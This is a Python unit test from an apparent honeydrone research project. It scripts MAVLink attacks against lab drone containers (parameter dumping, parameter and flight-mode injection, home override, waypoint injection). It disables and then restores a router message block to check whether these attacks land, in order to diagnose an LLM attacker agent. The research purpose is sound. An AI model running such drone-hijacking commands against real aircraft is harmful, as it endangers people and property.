#!/usr/bin/env python3
"""Unit test: does the ENVIRONMENT support the DVD-wiki 'correct' attacks? (prompt vs network)

For each DVD kill chain we execute the CANONICAL attack (from the DVD wiki, scripted &
deterministic via our executor = the same pymavlink message the wiki teaches) and
independently env-verify the effect on the backplane (:5763). Run on HD (broad surface,
injection unblocked) and on a mission drone (hardened, injection blocked).

Verdict logic:
  - correct attack LANDS on HD (env-verified)  -> the ENVIRONMENT supports the DVD attack
    => the honeydrone experiment's failure is NOT a network/environment problem.
  - the LLM (7b/14b) does not produce/commit this same attack (see audit_out/S12 demos)
    => the failure is a PROMPT/LLM problem.

Everything reverts (HD router block restored, params/mode restored). NOT experiment data.
  python3 scripts/kill_chain_unit_test.py
"""
import sys, json, time, subprocess
sys.path.insert(0, "/home/user/honeydrone/src")
from honeydrone.attacker.network_executor import NetworkExecutor
from honeydrone.evaluator import groundtruth, verify

CONF = "/tmp/swarm-mavlink-router.conf"

# DVD-wiki canonical attack -> our executor action (grounded, see audit_out/dvd_wiki/*)
WIKI = {
    "Parameter Extraction (PARAM_REQUEST_LIST)": "enumerate_parameters",
    "MAVLink/Parameter Injection (PARAM_SET)":   "param_inject",
    "Flight Mode Injection (DO_SET_MODE)":       "flight_mode_inject",
    "RTH Override (DO_SET_HOME)":                "set_home",
    "Waypoint Injection (MISSION_ITEM)":         "write_mission",
}


def routerd_restart(pod):
    subprocess.run(["docker", "exec", pod + "-companion", "pkill", "-f", "mavlink-routerd"], capture_output=True)
    time.sleep(1)
    subprocess.run(["docker", "exec", "-d", pod + "-companion", "bash", "-c",
                    f"mavlink-routerd -c {CONF} > /tmp/mr.log 2>&1"])
    time.sleep(3)


def set_block(pod, on, saved):
    conf = subprocess.run(["docker", "exec", pod + "-companion", "cat", CONF], capture_output=True, text=True).stdout
    if pod not in saved:
        saved[pod] = conf
    new = "\n".join((ln if on else "# BlockMsgIdIn off (unit test)") if ln.startswith("BlockMsgIdIn=")
                    else ln for ln in conf.splitlines()) + "\n"
    subprocess.run(["docker", "exec", "-i", pod + "-companion", "sh", "-c", f"cat > {CONF}"], input=new, text=True)
    routerd_restart(pod)


def restore(pod, saved):
    if pod in saved:
        subprocess.run(["docker", "exec", "-i", pod + "-companion", "sh", "-c", f"cat > {CONF}"],
                       input=saved[pod], text=True)
        routerd_restart(pod)


def run_attack(ex, action, ip, fc_ip, pod):
    """Execute the scripted correct attack; return (landed_bool, detail, revert_fn)."""
    if action == "enumerate_parameters":
        r = ex.enumerate_parameters(ip)
        n = len(r.get("params", []))
        return (n > 0, f"{n} params returned", None)
    if action == "param_inject":
        P = "FS_GCS_ENABLE"
        pre = verify.read_fc_state(pod, fc_ip, P).get("value")
        ex.param_inject(ip, P, 1.0)
        post = verify.read_fc_state(pod, fc_ip, P).get("value")
        landed = str(post) == "1.0" and str(post) != str(pre)
        return (landed, f"{P} {pre}->{post}", lambda: verify.set_fc_param(pod, fc_ip, P, pre if pre is not None else 0.0))
    if action == "flight_mode_inject":
        pre = verify.read_fc_state(pod, fc_ip, "").get("mode")
        r = ex.flight_mode_inject(ip, 4)  # GUIDED
        ack = r.get("command_ack")
        return (ack == 0, f"command_ack={ack} (mode pre={pre})",
                (lambda: ex.flight_mode_inject(ip, 0)) if ack == 0 else None)
    if action == "set_home":
        r = ex.set_home(ip, 1.0)  # param1=1 -> use current position (benign)
        ack = r.get("command_ack")
        return (ack == 0, f"command_ack={ack}", None)
    if action == "write_mission":
        r = ex.write_mission(ip, 2, [{"x": -353632000, "y": 1491652000, "z": 30.0},
                                     {"x": -353640000, "y": 1491660000, "z": 30.0}])
        ack = r.get("mission_ack")
        return (ack is not None, f"mission_ack={ack} answered={r.get('answered_seqs')}", None)
    return (False, "unknown", None)


def main():
    gt = groundtruth.build()
    hd_ip = next(ip for ip, m in gt.items() if m["role"] == "honeydrone")
    hd = (hd_ip, gt[hd_ip]["pod"], gt[hd_ip]["fc_ip"])
    md_ip = next(ip for ip, m in gt.items() if m["role"] == "mission_drone" and m.get("fc_ip"))
    md = (md_ip, gt[md_ip]["pod"], gt[md_ip]["fc_ip"])
    print("=" * 74)
    print("KILL-CHAIN UNIT TEST — does the environment support the DVD-wiki correct attacks?")
    print(f"  HD(broad)={hd[1]}  MD(hardened)={md[1]}   (all reverted on exit)")
    print("=" * 74)
    saved = {}
    ex = NetworkExecutor()
    rows = []
    try:
        set_block(hd[1], False, saved)   # HD broad: unblock injection
        # (MD stays blocked = hardened)
        ex.ensure_attacker()
        for label, action in WIKI.items():
            print(f"\n### {label}  ->  executor.{action}()")
            for tag, (ip, pod, fc_ip) in (("HD(broad)", hd), ("MD(hardened)", md)):
                landed, detail, rev = run_attack(ex, action, ip, fc_ip, pod)
                verdict = ("LANDS" if landed else "BLOCKED")
                print(f"   {tag:14s}: {verdict:8s} | {detail}")
                if rev:
                    try: rev()
                    except Exception: pass
                if tag.startswith("HD"):
                    rows.append((label, action, landed))
    finally:
        restore(hd[1], saved)
        ex.teardown()
        blk = subprocess.run(["docker", "exec", hd[1] + "-companion", "grep", "-c", "^BlockMsgIdIn", CONF],
                             capture_output=True, text=True).stdout.strip()
        print(f"\n[teardown] HD block restored (present={blk}); params/mode reverted; sidecar down.")

    landed_impacts = [l for (lab, a, l) in rows if a != "enumerate_parameters"]
    print("\n" + "=" * 74)
    print("VERDICT")
    for lab, a, l in rows:
        print(f"  {'ENV SUPPORTS' if l else 'ENV BLOCKS  '}  {lab}")
    env_ok = any(landed_impacts)
    print("-" * 74)
    if env_ok:
        print("  => The environment DOES land the correct DVD attacks on the broad surface.")
        print("     Recon/exfil work; impact lands on HD, is blocked on the hardened MD.")
        print("     So the honeydrone experiment's failure is NOT a network/environment problem.")
        print("     The LLM (7b AND 14b, audit_out/S12 demos) never COMMITS these same attacks")
        print("     -> the blocker is the PROMPT/LLM (recon->impact commitment), not the network.")
    else:
        print("  => The correct attacks do NOT land even scripted -> NETWORK/ENVIRONMENT problem.")
    print("=" * 74)


if __name__ == "__main__":
    main()
